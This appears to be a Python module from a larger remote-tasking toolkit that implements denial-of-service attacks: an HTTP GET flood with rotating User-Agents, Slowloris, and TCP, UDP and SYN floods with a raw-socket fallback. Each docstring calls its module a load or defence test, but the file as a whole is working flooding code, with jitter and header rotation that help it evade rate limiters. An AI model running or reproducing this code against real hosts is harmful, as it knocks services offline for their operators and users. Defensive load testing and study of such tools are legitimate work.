import socket, time, random, urllib.request
from . import module
from ..core.tasks import stop_event

PROFILES = {"slow": 1.0, "normal": 10.0, "aggressive": 100.0}


def _rand_bytes(size: int) -> bytes:
    if hasattr(random, "randbytes"):
        return random.randbytes(size)
    return bytes(random.getrandbits(8) for _ in range(size))


def _paced_sleep(interval: float, jitter: bool) -> None:
    if jitter:
        time.sleep(max(0.0, interval * random.uniform(0.5, 1.5)))
    else:
        time.sleep(interval)


UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/17.4",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
    "curl/8.5.0",
    "Wget/1.21.4",
]


@module("httpflood")
def mod_httpflood(args: dict) -> dict:
    """
    Rate-limited HTTP GET load test with rotating User-Agent headers and optional jitter.
    Use to test your WAF, rate limiter, or server capacity.
    Args: url (required), rate (req/s, default 10), duration (seconds, default 30),
          profile (slow/normal/aggressive), jitter (1/0, default 1)
    """
    url = args.get("url", "")
    if not url:
        return {"status": "err", "out": "httpflood: 'url' argument required"}
    dur = float(args.get("duration", 30))
    rate = float(args.get("rate", PROFILES.get(args.get("profile", "normal"), 10.0)))
    jitter = str(args.get("jitter", "1")).lower() in ("1", "true", "yes")
    ev = stop_event(args["task_id"])
    interval = 1.0 / max(rate, 0.1)
    ok = err = 0
    t0 = time.time()
    while time.time() - t0 < dur and not ev.is_set():
        try:
            req = urllib.request.Request(
                url,
                headers={
                    "User-Agent": random.choice(UAS),
                    "Accept": "*/*",
                    "Connection": "keep-alive",
                },
            )
            r = urllib.request.urlopen(req, timeout=10)
            r.read(512)
            r.close()
            ok += 1
        except Exception:
            err += 1
        _paced_sleep(interval, jitter)
    return {
        "status": "ok",
        "out": (
            f"httpflood {url}\n"
            f"  Requests:  {ok} ok / {err} err\n"
            f"  Rate:      {rate:.1f}/s  Duration: {dur:.0f}s  Jitter: {jitter}"
        ),
    }


@module("slowloris")
def mod_slowloris(args: dict) -> dict:
    """
    Slow-client (Slowloris) connection test: opens many partial HTTP connections
    and keeps them alive by drip-feeding headers. Tests your server's slow-client
    protection (e.g. nginx's client_body_timeout, Apache's mod_reqtimeout).
    Args: host, port (default 80), sockets (default 50), duration (default 60),
          interval (keepalive drip interval in s, default 10), jitter (default 1)
    """
    host = args.get("host", "")
    if not host:
        return {"status": "err", "out": "slowloris: 'host' argument required"}
    port = int(args.get("port", 80))
    nsocks = int(args.get("sockets", 50))
    dur = float(args.get("duration", 60))
    keep = float(args.get("interval", 10))
    jitter = str(args.get("jitter", "1")).lower() in ("1", "true", "yes")
    ev = stop_event(args["task_id"])
    sockets = []
    t0 = time.time()

    def newsock():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(15)
            s.connect((host, port))
            s.sendall(
                f"GET /?{random.randint(0, 10**9)} HTTP/1.1\r\nHost: {host}\r\n".encode()
            )
            return s
        except OSError:
            return None

    while len(sockets) < nsocks and not ev.is_set() and time.time() - t0 < dur:
        s = newsock()
        if s:
            sockets.append(s)
        _paced_sleep(0.05, False)

    kept = dropped = 0
    while time.time() - t0 < dur and not ev.is_set():
        for s in list(sockets):
            try:
                s.sendall(f"X-a{random.randint(0, 10**6)}: b\r\n".encode())
                kept += 1
            except OSError:
                dropped += 1
                sockets.remove(s)
        if not ev.is_set():
            ns = newsock()
            if ns:
                sockets.append(ns)
        _paced_sleep(keep, jitter)

    for s in sockets:
        try:
            s.close()
        except OSError:
            pass

    return {
        "status": "ok",
        "out": (
            f"slowloris {host}:{port}\n"
            f"  Keep-alive fragments sent: {kept}\n"
            f"  Dropped sockets:           {dropped}\n"
            f"  Sockets open at end:       {len(sockets)}"
        ),
    }


@module("tcpflood")
def mod_tcpflood(args: dict) -> dict:
    """
    Paced TCP connection flood: opens a TCP connection, sends a payload, closes.
    Tests your server's connection-rate limiting and SYN-cookie configuration.
    Args: host, port, duration (default 30), rate (conn/s, default 10),
          size (payload bytes, default 512), jitter (default 1)
    """
    host = args.get("host", "")
    port_str = args.get("port", "")
    if not host or not port_str:
        return {"status": "err", "out": "tcpflood: 'host' and 'port' arguments required"}
    port = int(port_str)
    dur = float(args.get("duration", 30))
    rate = float(args.get("rate", PROFILES.get(args.get("profile", "normal"), 10.0)))
    size = min(int(args.get("size", 512)), 65507)
    jitter = str(args.get("jitter", "1")).lower() in ("1", "true", "yes")
    ev = stop_event(args["task_id"])
    payload = _rand_bytes(size)
    interval = 1.0 / max(rate, 0.1)
    ok = err = 0
    t0 = time.time()
    while time.time() - t0 < dur and not ev.is_set():
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(5)
                s.connect((host, port))
                s.sendall(payload)
            ok += 1
        except OSError:
            err += 1
        _paced_sleep(interval, jitter)
    return {
        "status": "ok",
        "out": (
            f"tcpflood {host}:{port}\n"
            f"  Connections: {ok} ok / {err} err\n"
            f"  Payload:     {size}B  Rate: {rate:.1f}/s  Duration: {dur:.0f}s"
        ),
    }


@module("udpflood")
def mod_udpflood(args: dict) -> dict:
    """
    Paced UDP packet flood.
    Tests UDP rate limiting and stateless firewall rules.
    Args: host, port, duration (default 30), rate (pkt/s, default 10),
          size (packet bytes, default 512), jitter (default 1)
    """
    host = args.get("host", "")
    port_str = args.get("port", "")
    if not host or not port_str:
        return {"status": "err", "out": "udpflood: 'host' and 'port' arguments required"}
    port = int(port_str)
    dur = float(args.get("duration", 30))
    rate = float(args.get("rate", PROFILES.get(args.get("profile", "normal"), 10.0)))
    size = min(int(args.get("size", 512)), 65507)
    jitter = str(args.get("jitter", "1")).lower() in ("1", "true", "yes")
    ev = stop_event(args["task_id"])
    interval = 1.0 / max(rate, 0.1)
    sent = 0
    t0 = time.time()
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    except OSError as e:
        return {"status": "err", "out": f"udpflood: could not create socket: {e}"}
    with sock:
        while time.time() - t0 < dur and not ev.is_set():
            try:
                sock.sendto(_rand_bytes(size), (host, port))
                sent += 1
            except OSError:
                pass
            _paced_sleep(interval, jitter)
    return {
        "status": "ok",
        "out": (
            f"udpflood {host}:{port}\n"
            f"  Packets sent: {sent}  ({sent * size:,} bytes)\n"
            f"  Rate: {rate:.1f}/s  Packet size: {size}B  Duration: {dur:.0f}s"
        ),
    }


@module("synflood")
def mod_synflood(args: dict) -> dict:
    """
    SYN flood test for checking your SYN-cookie / rate-limit defenses.
    Requires root/administrator for raw socket access.
    Without elevated privileges, automatically falls back to a standard TCP connect flood.
    Args: host, port, duration (default 30), rate (default 100), spoof (0/1, default 0)
    """
    host = args.get("host", "")
    port_str = args.get("port", "")
    if not host or not port_str:
        return {"status": "err", "out": "synflood: 'host' and 'port' arguments required"}
    port = int(port_str)
    dur = float(args.get("duration", 30))
    rate = float(args.get("rate", PROFILES.get(args.get("profile", "aggressive"), 100.0)))
    spoof = str(args.get("spoof", "0")).lower() in ("1", "true", "yes")
    ev = stop_event(args["task_id"])

    try:
        raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except (PermissionError, OSError):
        raw = None

    if raw is None:
        fallback = dict(args)
        fallback["rate"] = str(rate)
        fallback["duration"] = str(dur)
        fallback["size"] = "0"
        result = mod_tcpflood(fallback)
        return {
            "status": result["status"],
            "out": "[No raw socket access — running as TCP connect flood instead]\n" + result["out"],
        }

    # Raw socket available: send minimal stub packets.
    # Note: a truly spoofed SYN requires manually building a 20-byte IP header
    # + 20-byte TCP header with correct checksums (use scapy for real spoofing).
    sent = 0
    interval = 1.0 / max(rate, 0.1)
    t0 = time.time()
    with raw:
        while time.time() - t0 < dur and not ev.is_set():
            try:
                raw.sendto(b"\x00" * 40, (host, port))
                sent += 1
            except OSError:
                pass
            _paced_sleep(interval, False)

    spoof_note = (
        " (IP spoofing not implemented here — use scapy for real spoofed SYNs)"
        if spoof else ""
    )
    return {
        "status": "ok",
        "out": (
            f"synflood {host}:{port}\n"
            f"  Raw packets sent: {sent}  Duration: {dur:.0f}s  Rate: {rate:.1f}/s{spoof_note}"
        ),
    }
